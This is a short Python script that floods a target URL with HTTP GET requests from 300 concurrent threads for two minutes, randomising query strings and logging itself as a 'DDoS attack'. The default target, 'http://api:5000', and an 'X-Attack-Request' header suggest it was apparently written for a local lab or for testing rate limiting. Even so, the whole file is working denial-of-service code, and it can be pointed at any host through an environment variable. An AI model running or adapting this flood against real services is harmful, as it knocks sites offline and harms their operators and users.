import threading
import requests
import time
import random
import logging
import os

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

TARGET_URL = os.getenv('TARGET_URL', 'http://api:5000')
NUM_THREADS = 300  # Increased thread count
DURATION = 120

def attack(thread_id):
    logger.info(f"Thread {thread_id} started")
    session = requests.Session()
    headers = {
        "User-Agent": f"Mozilla/5.0 (X11; Linux x86_64) Thread-{thread_id}",
        "Accept-Language": "en-US,en;q=0.9",
        "X-Attack-Request": "true"
    }
    
    end_time = time.time() + DURATION
    request_count = 0
    
    while time.time() < end_time:
        try:
            path = f"/api/v1/data?rand={random.randint(1,100000)}"
            session.get(f"{TARGET_URL}{path}", headers=headers, timeout=1)
            request_count += 1
            time.sleep(0.001)  # Reduced sleep time
            
        except Exception as e:
            logger.debug(f"Thread {thread_id} error: {str(e)}")
            time.sleep(0.1)
    
    logger.info(f"Thread {thread_id} finished - {request_count} requests")

def main():
    logger.info(f"🔥 Starting DDoS attack with {NUM_THREADS} threads to {TARGET_URL}")
    
    threads = []
    for i in range(NUM_THREADS):
        thread = threading.Thread(target=attack, args=(i,))
        thread.daemon = True
        thread.start()
        threads.append(thread)
    
    for thread in threads:
        thread.join()
    
    logger.info("✅ Attack completed")

if __name__ == "__main__":
    main()